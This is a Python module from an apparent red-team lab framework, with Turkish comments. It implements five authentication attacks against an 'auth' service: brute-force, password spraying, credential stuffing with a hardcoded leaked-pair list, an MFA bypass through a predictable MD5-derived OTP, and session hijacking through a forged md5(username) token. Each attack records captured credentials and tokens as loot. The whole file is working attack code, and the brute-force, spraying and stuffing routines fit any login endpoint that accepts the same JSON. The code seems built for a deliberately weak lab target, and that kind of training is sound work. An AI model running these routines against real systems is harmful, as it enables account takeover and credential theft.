"""redteam/auth_attacks.py - Kimlik saldirilari (auth hedefine karsi)."""
from __future__ import annotations

import hashlib
from typing import Dict

import requests

from .base import Attack, AttackResult, Step

COMMON_PASSWORDS = ["123456", "password", "qwerty", "admin", "letmein",
                    "Summer2024", "welcome", "iloveyou", "111111"]
USERS = ["admin", "alice", "bob", "carol", "dave", "eve"]


def _login(base, u, p):
    return requests.post(base + "/login", json={"username": u, "password": p},
                         timeout=5)


class BruteForce(Attack):
    id = "bruteforce"
    name = "Brute-force (tek kullanici, parola sozlugu)"
    tier = "C"
    treatment = "CANLI"
    desc = "Rate-limit/kilit yok -> bir kullaniciya sozluk denemesi."

    def run(self, targets: Dict[str, str]) -> AttackResult:
        base = targets["auth"]
        r = AttackResult(self.name, False)
        target_user = "bob"
        for i, pw in enumerate(COMMON_PASSWORDS, 1):
            resp = _login(base, target_user, pw)
            if resp.status_code == 200 and resp.json().get("success"):
                r.steps.append(Step("Deneme #{i}".format(i=i),
                                    "{u}:{p} -> BASARILI".format(u=target_user, p=pw)))
                r.loot.append("{u}:{p}".format(u=target_user, p=pw))
                r.success = True
                r.note = "{n} denemede parola kirildi.".format(n=i)
                return r
        r.note = "Sozlukte parola bulunamadi."
        return r


class PasswordSpray(Attack):
    id = "spray"
    name = "Password spraying (tek parola, cok kullanici)"
    tier = "B"
    treatment = "CANLI"
    desc = "Kilit tetiklememek icin bir parolayi tum kullanicilarda dener."

    def run(self, targets: Dict[str, str]) -> AttackResult:
        base = targets["auth"]
        r = AttackResult(self.name, False)
        for spray_pw in COMMON_PASSWORDS[:4]:
            for u in USERS:
                resp = _login(base, u, spray_pw)
                if resp.status_code == 200 and resp.json().get("success"):
                    r.steps.append(Step("Isabet",
                                        "{u}:{p}".format(u=u, p=spray_pw)))
                    r.loot.append("{u}:{p}".format(u=u, p=spray_pw))
        r.success = bool(r.loot)
        r.note = "{n} hesap ele gecirildi.".format(n=len(r.loot))
        return r


class CredStuffing(Attack):
    id = "cred-stuffing"
    name = "Credential stuffing (sizmis user:pass ciftleri)"
    tier = "C"
    treatment = "CANLI"
    desc = "Baska sizintidan geldigi varsayilan cift listesini dener."

    LEAKED = [("alice", "Summer2024"), ("bob", "hunter2"),
              ("carol", "123456"), ("dave", "qwerty"), ("mallory", "x")]

    def run(self, targets: Dict[str, str]) -> AttackResult:
        base = targets["auth"]
        r = AttackResult(self.name, False)
        for u, p in self.LEAKED:
            resp = _login(base, u, p)
            if resp.status_code == 200 and resp.json().get("success"):
                r.steps.append(Step("Gecerli cift", "{u}:{p}".format(u=u, p=p)))
                r.loot.append("{u}:{p}".format(u=u, p=p))
        r.success = bool(r.loot)
        r.note = "{n} sizmis cift hala gecerli.".format(n=len(r.loot))
        return r


class MfaBypass(Attack):
    id = "mfa-bypass"
    name = "MFA bypass (tahmin edilebilir OTP)"
    tier = "A"
    treatment = "CANLI"
    desc = "OTP algoritmasi zayif -> admin OTP'si hesaplanir."

    def run(self, targets: Dict[str, str]) -> AttackResult:
        base = targets["auth"]
        r = AttackResult(self.name, False)
        u = "admin"
        # Saldirgan zayif OTP semasini biliyor (deterministik).
        otp = str(int(hashlib.md5(("otp:" + u).encode()).hexdigest(), 16)
                  % 1000000).zfill(6)
        r.steps.append(Step("OTP hesaplandi",
                            "admin icin tahmin edilen OTP: " + otp))
        resp = requests.post(base + "/verify-otp",
                             json={"username": u, "otp": otp}, timeout=5)
        if resp.status_code == 200 and resp.json().get("success"):
            token = resp.json().get("token")
            r.loot.append("admin token: " + str(token))
            r.steps.append(Step("MFA atlatildi", "admin oturum token'i alindi"))
            r.success = True
            r.note = "MFA, tahmin edilebilir OTP ile atlatildi."
        else:
            r.note = "OTP tutmadi."
        return r


class SessionHijack(Attack):
    id = "session-hijack"
    name = "Session hijacking (tahmin edilebilir token)"
    tier = "A"
    treatment = "CANLI"
    desc = "Token = md5(kullanici)[:16] -> admin token'i uretilir."

    def run(self, targets: Dict[str, str]) -> AttackResult:
        base = targets["auth"]
        r = AttackResult(self.name, False)
        u = "admin"
        forged = hashlib.md5(u.encode()).hexdigest()[:16]
        r.steps.append(Step("Token forge edildi",
                            "admin icin uretilen token: " + forged))
        resp = requests.get(base + "/me",
                            headers={"Authorization": "Bearer " + forged},
                            timeout=5)
        if resp.status_code == 200 and resp.json().get("success"):
            data = resp.json()
            r.loot.append("admin oturumu: " + str(data.get("secret_note")))
            r.steps.append(Step("Oturum ele gecirildi",
                                "role={} secret={}".format(
                                    data.get("role"), data.get("secret_note"))))
            r.success = True
            r.note = "Tahmin edilebilir token ile admin oturumu ele gecirildi."
        else:
            r.note = "Token gecersiz."
        return r
